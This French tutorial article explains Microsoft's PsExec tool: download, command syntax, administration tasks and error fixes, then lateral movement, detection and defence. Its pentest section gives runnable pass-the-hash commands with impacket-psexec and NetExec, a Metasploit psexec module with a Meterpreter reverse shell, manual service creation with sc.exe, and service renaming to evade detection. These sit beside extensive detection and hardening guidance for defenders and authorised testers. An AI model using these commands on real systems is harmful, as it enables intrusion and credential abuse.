---
title: "PsExec : téléchargement, commandes, erreurs et pentest"
description: "PsExec expliqué : téléchargement officiel, commandes distantes, PowerShell, SYSTEM et erreur Access is denied. Pass the hash avec Impacket, traces et défenses."
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2027-01-01
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
slug: psexec
keyword: psexec
ai_label: translated
---
**PsExec est l'outil Microsoft qui exécute une commande sur un autre ordinateur Windows via le réseau.** Vous trouverez ici le téléchargement officiel, les commandes prêtes à l'emploi et la solution aux erreurs les plus courantes. Puis le côté offensif : comment l'utiliser pour le mouvement latéral, y compris depuis Kali et avec le seul hash, quelles traces il laisse et comment l'arrêter.

## Qu'est-ce que PsExec et à quoi sert-il ?

PsExec fait partie de **PsTools**, la collection gratuite d'outils Sysinternals, qui appartiennent à Microsoft. Vous lui donnez le nom d'un ordinateur et une commande : il l'exécute là-bas et vous renvoie le résultat. Vous n'avez rien à installer au préalable sur cette machine.

Un administrateur s'en sert pour lancer un contrôle sur de nombreuses machines ou réparer un PC distant. Un attaquant l'utilise pour la même raison : avec un mot de passe valide, il passe d'un ordinateur au suivant. MITRE le référence sous S0029 et le relie à des groupes comme Volt Typhoon, Turla et Akira.

## Téléchargement et installation de PsExec

Téléchargez-le uniquement depuis la [page officielle Microsoft](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec). Un `psexec.exe` récupéré ailleurs peut avoir été altéré. Depuis PowerShell :

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Vérifie la signature de Microsoft
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

Il n'y a pas de programme d'installation : copiez-le dans un dossier du `PATH` et lancez-le. Dans l'archive vous trouvez `PsExec.exe` et `PsExec64.exe`, celui pour les systèmes 64 bits. La première fois, acceptez la licence, sinon un script reste bloqué à attendre la fenêtre :

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

Ça fonctionne à partir de Windows 8.1 et de Windows Server 2012. Si l'antivirus le signale comme « remote admin », cela ne veut pas dire qu'il est infecté : Microsoft explique que les outils sont propres, mais que des virus les ont utilisés.

## Comment fonctionne PsExec

PsExec utilise des éléments que Windows possède déjà : le partage de fichiers (**SMB**, port 445) et les services, c'est-à-dire les programmes qui tournent en arrière-plan.

![Ce que fait PsExec quand vous lancez une commande](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtWb3RyZSBQQyB8IE9yZGluYXRldXIgZGlzdGFudCZxdW90OywgJnF1b3Q7ISAxICZndDsgMiB8IEVudHJlIGRhbnMgbGUgcGFydGFnZSBhZG1pbmlzdHJhdGlmJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IENvcGllIGxlIGZpY2hpZXIgUFNFWEVTVkMuZXhlJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IENyw6llIGV0IGxhbmNlIGxlIHNlcnZpY2UgUFNFWEVTVkMmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgUmVudm9pZSBsZSByw6lzdWx0YXQgZGUgbGEgY29tbWFuZGUmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzkzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iOTYuMjAwOCIgeT0iODkiIHdpZHRoPSIzNjcuNTk4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBFbnRyZSBkYW5zIGxlIHBhcnRhZ2UgYWRtaW5pc3RyYXRpZjwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMTM4IiB4Mj0iNDEwIiB5Mj0iMTM4IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIxMDkuMTA1IiB5PSIxNjIiIHdpZHRoPSIzNDEuNzkiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIENvcGllIGxlIGZpY2hpZXIgUFNFWEVTVkMuZXhlPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIyMTEiIHgyPSI0MTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9Ijg3LjUzMzgiIHk9IjIzNSIgd2lkdGg9IjM4NC45MzIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIENyw6llIGV0IGxhbmNlIGxlIHNlcnZpY2UgUFNFWEVTVkM8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjI4NCIgeDI9IjQxMCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iOTMuNjk3IiB5PSIzMDgiIHdpZHRoPSIzNzIuNjA2IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzMwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBSZW52b2llIGxlIHLDqXN1bHRhdCBkZSBsYSBjb21tYW5kZTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMzU3IiB4Mj0iMTUwIiB5Mj0iMzU3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Vm90cmUgUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5PcmRpbmF0ZXVyIGRpc3RhbnQ8L3RleHQ+Cjwvc3ZnPgo=)

Le résultat revient par un **named pipe**, un canal avec un nom que deux programmes utilisent pour se parler. À la fin, le service est supprimé. Il n'y a pas d'interrupteur pour activer PsExec : sur l'ordinateur distant, trois choses doivent être présentes.

- **Le port 445 ouvert** vers l'ordinateur distant.
- **Un compte administrateur** sur cette machine. Il n'est pas nécessaire d'être Domain Admin.
- **Le partage `ADMIN$`** accessible et inscriptible : c'est le dossier `C:\Windows` vu depuis le réseau, que Windows crée tout seul.

Pour vérifier tout cela d'un coup, essayez de vous connecter au partage. L'astérisque fait apparaître la demande de mot de passe : celui-ci ne reste ainsi pas écrit en clair :

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

Les détails du protocole sont dans le guide sur SMB et le port 445.

## Commandes PsExec : syntaxe et exemples

D'abord l'ordinateur, puis les options, et à la fin la commande à exécuter :

```cmd
psexec \\computer [options] command [arguments]
```

| Option | Ce qu'elle fait |
| --- | --- |
| `-u` et `-p` | Utilisateur et mot de passe. Sans `-p`, le mot de passe est demandé et n'apparaît pas |
| `-s` | Exécute en tant que SYSTEM, le compte le plus puissant de la machine |
| `-h` | Utilise les droits d'administrateur complets, si le compte les a |
| `-i` | Affiche le programme sur le bureau de la session indiquée |
| `-c` | Copie d'abord votre programme sur l'ordinateur distant |
| `-d` | N'attend pas la fin du programme |
| `-l` | Exécute avec les droits d'un utilisateur limité |
| `-w` | Dossier de travail sur l'ordinateur distant |
| `-n` | Secondes d'attente pour la connexion |
| `-r` | Change le nom du service |
| `-accepteula`, `-nobanner` | Pas de fenêtre de licence, pas d'en-tête |

Évitez `-p` quand vous le pouvez. Sur le réseau, le mot de passe voyage chiffré, mais sur votre PC il reste dans la ligne de commande, que les journaux de Windows peuvent enregistrer.

### Ouvrir une invite de commandes distante

C'est l'usage le plus courant : une fenêtre `cmd` qui travaille sur l'autre ordinateur.

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

Tapez `hostname` pour vérifier sur quelle machine vous êtes, et `exit` pour sortir. Si une seule commande vous suffit, placez-la à la fin :

```cmd
:: Configuration réseau
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: Qui est connecté
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: Avec un pipe, il faut cmd /c
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

Sans `-u`, la commande s'exécute avec votre compte, mais, de là-bas, elle n'accède à aucune autre ressource réseau. Si elle doit lire un dossier partagé, indiquez l'utilisateur avec `-u`.

### PsExec en SYSTEM ou en administrateur

Avec `-s`, la commande s'exécute en tant que **SYSTEM**. Cela permet d'accéder à ce que même un administrateur ne peut pas toucher, par exemple les clés de registre SAM et SECURITY. Cela fonctionne aussi sur votre PC, si vous n'indiquez pas d'ordinateur :

```cmd
:: Invite en SYSTEM sur l'ordinateur distant
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: Registre système en SYSTEM sur votre PC
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

Pour les droits complets de votre compte, sans devenir SYSTEM, utilisez `-h`. Pour le second exemple, ouvrez l'invite avec « Exécuter en tant qu'administrateur ».

### PsExec avec PowerShell

PowerShell est un programme comme les autres : vous le mettez à la place de `cmd.exe`. Pour un script, copiez-le d'abord sur l'ordinateur distant et indiquez le chemin complet, car `-c` ne copie que les programmes exécutables :

```cmd
:: Une seule commande
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: Un script
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### Lancer des programmes, des batch et des MSI

```cmd
:: Copie un programme depuis votre PC et l'exécute
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: Un fichier batch déjà présent là-bas
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: Un paquet MSI, sans fenêtre et sans redémarrage
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

Les chemins après la commande sont toujours ceux de l'ordinateur distant.

### Plusieurs ordinateurs à la fois

Écrivez un nom par ligne dans un fichier texte et passez-le avec l'arobase :

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

Avec `\\*`, la commande part sur tous les ordinateurs du domaine. Testez d'abord sur un seul : avec cette syntaxe, la moindre erreur se répète partout.

### Activer des services et redémarrer un PC à distance

Ce sont les tâches pour lesquelles un administrateur ouvre PsExec le plus souvent, en général quand les autres accès sont encore fermés :

```cmd
:: Active PowerShell Remoting
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: Active le Bureau à distance
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Met à jour les stratégies de groupe
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: Redémarre dans une minute : ici PsExec n'est pas nécessaire
shutdown /r /m \\192.168.10.50 /t 60
```

Pour le Bureau à distance, il faut aussi que sa règle dans le pare-feu soit activée. Un attaquant utilise les mêmes commandes pour s'ouvrir une seconde voie : si vous les trouvez dans les journaux, demandez qui les a lancées.

## PsExec : Access is denied et autres erreurs

**Access is denied** (accès refusé) a trois causes fréquentes :

1. **Le compte n'est pas administrateur** sur cet ordinateur. Vérifiez-le avec `net use`, comme indiqué plus haut.
2. **C'est un compte local et Windows lui retire les droits depuis le réseau.** C'est une protection de l'UAC : elle vaut pour les comptes locaux, pas pour ceux de domaine. La solution propre est un compte de domaine administrateur de ce PC.
3. **L'antivirus bloque** la copie du fichier ou la création du service. Consultez ses alertes sur l'ordinateur distant.

Pour savoir si la protection UAC est active, sur l'ordinateur distant :

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

Si la valeur n'existe pas ou vaut 0, la protection est là. Avec 1, elle est désactivée : c'est acceptable en laboratoire, pas en entreprise, car elle rouvre la voie aux comptes locaux volés.

| Message | Que vérifier |
| --- | --- |
| PsExec n'est pas reconnu en tant que commande | L'invite ne trouve pas le fichier : entrez dans le dossier où vous l'avez extrait, ou copiez-le dans `C:\Windows\System32` |
| `The network path was not found` | Ordinateur éteint, mauvais nom ou port 445 fermé. Essayez avec l'adresse IP |
| `Couldn't install PSEXESVC service` | Permissions, antivirus ou partage `ADMIN$` désactivé |
| `The specified service already exists` | Le service de la tentative précédente est resté : supprimez-le avec `sc delete PSEXESVC` |
| `The handle is invalid` | Réessayez avec `-h` ou avec `-i` |

## PsExec dans le pentest : mouvement latéral

Le mouvement latéral consiste à passer d'un ordinateur compromis aux autres. Avec un mot de passe ou un hash d'administrateur, PsExec vous donne un shell SYSTEM en quelques secondes. Les commandes qui suivent sont destinées aux laboratoires, aux CTF et aux tests autorisés par écrit.

Les identifiants viennent en général d'un dump des identifiants, du Kerberoasting ou d'un mot de passe réutilisé. Avant de lancer PsExec partout, demandez à BloodHound quelle machine vous rapproche de la cible : chaque tentative laisse des traces.

### impacket-psexec depuis Kali

Sous Linux on utilise `psexec.py` d'Impacket, qui s'appelle `impacket-psexec` sur Kali. Il fait la même chose avec un service différent, et au lieu du mot de passe il accepte aussi le hash ou un ticket :

```bash
# Le mot de passe est demandé
impacket-psexec CORP/administrator@192.168.10.50

# Avec le hash NT (pass the hash)
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# Avec un ticket Kerberos déjà en votre possession
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# Une seule commande, sans ouvrir le shell
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

Le pass the hash fonctionne parce que Windows, avec l'authentification NTLM, utilise le hash et non le mot de passe. Avec Kerberos, il utilise le nom de l'ordinateur, jamais l'IP. Depuis le shell, `lget` télécharge un fichier et `lput` en envoie un. Si les lettres accentuées s'affichent mal, ajoutez `-codec ibm850`.

### Trouver où les identifiants fonctionnent

NetExec teste un compte sur tout le réseau. Là où apparaît `Pwn3d!`, vous êtes administrateur, donc PsExec fonctionnera :

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# Exécute une commande
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

Renseignez-vous d'abord sur la stratégie de verrouillage des comptes. Un mauvais hash essayé plusieurs fois peut verrouiller le compte d'un vrai utilisateur.

### PsExec avec Metasploit

Le module de Metasploit fait le même travail et vous laisse une session Meterpreter. Dans `SMBPass` vous pouvez mettre le mot de passe ou la paire de hash :

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

Il dépose un programme sur la cible, donc un antivirus le bloque plus facilement.

### Faire la même chose sans PsExec

PsExec automatise quelque chose que Windows sait déjà faire avec `sc.exe`. Si vous ne pouvez pas apporter d'outils, créez vous-même le service :

```cmd
:: Crée le service, le lance et lit le résultat
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: Nettoie
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

Le lancement se termine par une erreur de délai dépassé, car `cmd.exe` n'est pas un vrai service. La commande, elle, a déjà été exécutée. Si en revanche la machine sort sur Internet, PsExec peut être lancé sans le télécharger :

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### Changer le nom du service : ce qui reste visible

Dans un test convenu, vous pouvez vérifier si le défenseur cherche seulement le nom `PSEXESVC` :

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

Le nom change, le reste non. Windows enregistre quand même un nouveau service. Dans le code d'Impacket 0.13.1, les noms des pipes restent aussi identiques : le principal s'appelle `RemCom_communicaton`, avec une faute de frappe qu'aucun programme normal n'a.

## Alternatives à PsExec

| Outil | Port | Copie un fichier | Crée un service | Quand le choisir |
| --- | --- | --- | --- | --- |
| PsExec | 445 | Oui | Oui | Vous êtes sous Windows et il vous faut SYSTEM tout de suite |
| impacket-psexec | 445 | Oui | Oui | Vous êtes sous Linux, ou vous n'avez que le hash |
| smbexec | 445 | Non | Oui, à chaque commande | Le programme déposé est bloqué |
| wmiexec | 135 et 445 | Non | Non | Vous voulez éviter le service |
| dcomexec | 135 et 445 | Non | Non | WMI est bloqué |
| Evil-WinRM | 5985 | Non | Non | WinRM est actif et vous voulez PowerShell |

Pour administrer vos ordinateurs au quotidien, le meilleur choix est PowerShell Remoting : pas de fichiers copiés et pas de services créés. PsExec reste pratique quand WinRM est éteint ou quand il vous faut SYSTEM.

## PSEXESVC.exe : reconnaître PsExec dans les journaux

`PSEXESVC.exe` est la partie de PsExec qui tourne sur l'ordinateur distant, dans `C:\Windows`. Si vous la trouvez et qu'aucun administrateur n'utilise PsExec, traitez-la comme une intrusion tant que vous n'avez pas d'explication.

| Événement | Journal | Ce qu'il vous dit |
| --- | --- | --- |
| 7045 | System | Un service a été installé : nom, fichier et compte |
| 4697 | Security | La même chose, si l'audit « Security System Extension » est activé |
| 4624 type 3 | Security | Ouverture de session réseau : qui et d'où |
| 4672 | Security | La session disposait de droits d'administrateur |
| 5145 | Security | Fichier ouvert ou écrit dans `ADMIN$` |
| Sysmon 11 | Sysmon | Fichier créé dans `C:\Windows` |
| Sysmon 17 et 18 | Sysmon | Pipe créé ou utilisé |

Commencez par le 7045, qui ne demande aucune configuration. Cherchez tous les nouveaux services, pas seulement ceux au nom connu :

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

Puis croisez les signaux : une ouverture de session de type 3, un nouveau fichier dans `C:\Windows` et un nouveau service dans la même minute, c'est PsExec ou un outil semblable, quel que soit le nom. Ce que signifie le type 3 est expliqué dans le guide sur les types de logon.

### Les traces qu'on oublie souvent

Nous avons ouvert le programme officiel pour voir ce qu'il écrit, sans l'exécuter. En plus du service, il utilise un fichier de clé :

- **`PSEXEC-<HOST>-<8 digits>.key`** dans `C:\Windows`. Le nom suit toujours ce schéma, c'est donc un bon indice même si le service a un autre nom.
- **`\pipe\PSEXESVC`**, le pipe de PsExec. Pour Impacket, cherchez `RemCom_`.
- **`EulaAccepted`** dans le registre de l'ordinateur d'où est partie l'attaque : cela indique que quelqu'un y a utilisé PsExec.

```powershell
# Sur l'ordinateur visé
Get-ChildItem C:\Windows\PSEXEC-*.key

# Sur l'ordinateur de départ, avec l'utilisateur suspect
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### Supprimer un service resté en place

Si la connexion tombe, le service peut rester. Si vous soupçonnez une attaque, sauvegardez d'abord les fichiers et les journaux, puis :

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## Comment se défendre contre PsExec

PsExec n'exploite pas une faille : il utilise des identifiants valides. Supprimer le programme ne sert pas à grand-chose, il faut rendre inutilisables les mots de passe volés. Par ordre d'importance :

1. **Des mots de passe différents pour chaque administrateur local**, avec [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), qui les change tout seul. Ainsi un hash volé ne vaut que pour un seul PC.
2. **Port 445 fermé entre les postes des utilisateurs.** Deux postes n'ont presque jamais besoin de se parler, et le pare-feu de Windows suffit.
3. **`LocalAccountTokenFilterPolicy` à 0** ou absent, comme dans la configuration d'origine de Windows.
4. **La règle de Defender** qui bloque les processus créés par PsExec et WMI. Activez-la d'abord en mode audit.
5. **Administrateurs du domaine seulement sur les serveurs qui en ont besoin**, jamais sur les PC ordinaires.

La règle de Defender s'active ainsi, depuis PowerShell en tant qu'administrateur :

```powershell
# D'abord en mode audit uniquement, pour voir ce qu'elle bloquerait
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

Quand vous ne voyez plus d'usages légitimes, passez de `AuditMode` à `Enabled`. Ne l'utilisez pas si vous gérez les PC avec Microsoft Configuration Manager : son client dépend de WMI.

## Questions fréquentes sur PsExec

### PsExec est-il un virus ou est-il sûr ?

C'est un outil Microsoft signé, donc il est sûr si vous le téléchargez depuis le site officiel. Les antivirus le signalent parce que beaucoup d'attaquants l'utilisent.

### Comment utiliser PsExec avec un autre utilisateur ?

Avec `-u DOMAIN\user`. Le mot de passe vous est demandé. Pour les droits complets d'administrateur, ajoutez `-h`.

### PsExec fonctionne-t-il avec le hash au lieu du mot de passe ?

Celui de Sysinternals n'a pas d'option pour le hash. `impacket-psexec`, lui, le permet, avec `-hashes`.

### PsExec est-il inclus dans Windows 11 ?

Non, il faut le télécharger à part. Ensuite on l'utilise comme dans les versions précédentes.

### PsExec laisse-t-il des traces ?

Oui : au minimum l'événement 7045 et l'ouverture de session réseau. Changer le nom du service ne les supprime pas.

## Sources

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Attack surface reduction rules reference - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
